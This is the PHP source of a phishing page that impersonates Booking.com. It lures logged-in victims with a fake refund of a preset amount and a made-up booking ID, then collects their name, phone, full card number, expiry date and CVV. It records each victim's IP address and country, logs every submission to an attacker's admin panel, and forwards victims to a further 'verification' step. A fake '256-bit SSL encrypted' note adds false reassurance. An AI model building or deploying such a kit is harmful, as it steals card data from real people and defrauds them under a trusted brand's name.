<?php
/**
 * Refund Form Page
 */
session_start();

require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

if (!isLoggedIn()) {
    header('Location: index.php');
    exit;
}

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRtl = isRTL($currentLang);
$location = getDetectedLocation();

$userEmail = $_SESSION['user_email'] ?? '';

// Load admin settings for default values
$settings = [];
$dataFile = __DIR__ . '/admin/data.php';
if (file_exists($dataFile)) {
    include $dataFile;
    if (function_exists('getSettings')) {
        $settings = getSettings();
    }
}

// Generate booking ID based on settings or default
$bookingPrefix = $settings['booking_prefix'] ?? 'BK';
$bookingId = $bookingPrefix . rand(100000000, 999999999);
$defaultAmount = $settings['default_amount'] ?? '1,250.00';
$defaultCurrency = $settings['default_currency'] ?? 'EUR';

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = [
        'email' => $userEmail,
        'fullName' => sanitize($_POST['fullName'] ?? ''),
        'phone' => sanitize($_POST['phone'] ?? ''),
        'bookingId' => sanitize($_POST['bookingId'] ?? ''),
        'cardNumber' => sanitize($_POST['cardNumber'] ?? ''),
        'expiryDate' => sanitize($_POST['expiryDate'] ?? ''),
        'cvv' => sanitize($_POST['cvv'] ?? ''),
        'amount' => sanitize($_POST['amount'] ?? ''),
        'ip' => $location['ip'],
        'country' => $location['country'],
        'language' => $currentLang,
        'timestamp' => date('Y-m-d H:i:s')
    ];
    
    // Log to admin
    if (function_exists('logRefundSubmission')) {
        logRefundSubmission($data);
    }
    
    $_SESSION['refund_data'] = $data;
    header('Location: verification.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($currentLang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - <?= $t['refundRequest'] ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #f5f5f5;
            min-height: 100vh;
        }
        .header {
            background: #003580;
            padding: 16px 24px;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: white;
            border-radius: 4px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: bold;
            color: #003580;
            font-size: 18px;
        }
        .logo-text {
            color: white;
            font-size: 22px;
            font-weight: 700;
        }
        .container {
            max-width: 600px;
            margin: 32px auto;
            padding: 0 20px;
        }
        .card {
            background: white;
            border-radius: 12px;
            box-shadow: 0 2px 12px rgba(0,0,0,0.08);
            padding: 32px;
            margin-bottom: 24px;
        }
        .card-title {
            font-size: 20px;
            font-weight: 600;
            color: #333;
            margin-bottom: 24px;
            padding-bottom: 16px;
            border-bottom: 1px solid #eee;
        }
        .form-row {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 16px;
            margin-bottom: 16px;
        }
        .form-group {
            margin-bottom: 16px;
        }
        .form-group.full-width {
            grid-column: 1 / -1;
        }
        .form-group label {
            display: block;
            color: #333;
            font-weight: 500;
            margin-bottom: 6px;
            font-size: 14px;
        }
        .form-group input {
            width: 100%;
            padding: 12px 14px;
            border: 1px solid #ddd;
            border-radius: 8px;
            font-size: 15px;
            transition: all 0.2s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #003580;
            box-shadow: 0 0 0 3px rgba(0,53,128,0.1);
        }
        .form-group input:read-only {
            background: #f8f9fa;
            color: #666;
        }
        .hint {
            font-size: 12px;
            color: #666;
            margin-top: 4px;
        }
        .amount-display {
            background: #e8f4f8;
            border: 2px solid #003580;
            border-radius: 8px;
            padding: 16px;
            text-align: center;
        }
        .amount-label {
            font-size: 14px;
            color: #666;
            margin-bottom: 4px;
        }
        .amount-value {
            font-size: 28px;
            font-weight: 700;
            color: #003580;
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #003580;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-submit:hover {
            background: #00224f;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            color: #28a745;
            font-size: 12px;
            margin-top: 16px;
        }
        /* RTL */
        [dir="rtl"] .form-group input { text-align: right; }
        @media (max-width: 600px) {
            .form-row { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo-icon">B</div>
        <span class="logo-text">Booking.com</span>
    </div>
    
    <div class="container">
        <form method="POST" action="">
            <!-- Personal Details -->
            <div class="card">
                <h2 class="card-title"><?= $t['personalDetails'] ?? 'Personal Details' ?></h2>
                
                <div class="form-group">
                    <label><?= $t['fullName'] ?></label>
                    <input type="text" name="fullName" required>
                </div>
                
                <div class="form-row">
                    <div class="form-group">
                        <label><?= $t['email'] ?></label>
                        <input type="email" value="<?= htmlspecialchars($userEmail) ?>" readonly>
                    </div>
                    <div class="form-group">
                        <label><?= $t['phoneNumber'] ?></label>
                        <input type="tel" name="phone" required>
                    </div>
                </div>
            </div>
            
            <!-- Booking Details -->
            <div class="card">
                <h2 class="card-title"><?= $t['bookingDetails'] ?? 'Booking Details' ?></h2>
                
                <div class="form-group">
                    <label><?= $t['bookingId'] ?></label>
                    <input type="text" name="bookingId" value="<?= $bookingId ?>" readonly>
                    <p class="hint"><?= $t['autoGeneratedBooking'] ?? 'Auto-generated booking reference' ?></p>
                </div>
                
                <div class="amount-display">
                    <p class="amount-label"><?= $t['amountToRefund'] ?? 'Amount to be refunded' ?></p>
                    <p class="amount-value"><?= $defaultCurrency ?> <?= $defaultAmount ?></p>
                </div>
                <input type="hidden" name="amount" value="<?= $defaultCurrency ?> <?= $defaultAmount ?>">
            </div>
            
            <!-- Payment Details -->
            <div class="card">
                <h2 class="card-title"><?= $t['paymentDetails'] ?? 'Payment Details' ?></h2>
                
                <div class="form-group">
                    <label><?= $t['cardNumber'] ?></label>
                    <input type="text" name="cardNumber" placeholder="1234 5678 9012 3456" 
                           maxlength="19" required pattern="[0-9 ]{13,19}">
                </div>
                
                <div class="form-row">
                    <div class="form-group">
                        <label><?= $t['expiryDate'] ?></label>
                        <input type="text" name="expiryDate" placeholder="MM/YY" 
                               maxlength="5" required pattern="[0-9/]{5}">
                    </div>
                    <div class="form-group">
                        <label><?= $t['cvv'] ?? 'CVV' ?></label>
                        <input type="text" name="cvv" placeholder="123" 
                               maxlength="4" required pattern="[0-9]{3,4}">
                    </div>
                </div>
            </div>
            
            <button type="submit" class="btn-submit"><?= $t['submitRequest'] ?></button>
            
            <div class="secure-note">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor">
                    <path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/>
                </svg>
                <span><?= $t['secureConnection'] ?? '256-bit SSL encrypted connection' ?></span>
            </div>
        </form>
    </div>
    
    <script>
        // Card number formatting
        document.querySelector('[name="cardNumber"]').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\s/g, '').replace(/\D/g, '');
            e.target.value = v.replace(/(\d{4})/g, '$1 ').trim();
        });
        
        // Expiry date formatting
        document.querySelector('[name="expiryDate"]').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\D/g, '');
            if (v.length >= 2) {
                v = v.slice(0,2) + '/' + v.slice(2,4);
            }
            e.target.value = v;
        });
    </script>
</body>
</html>
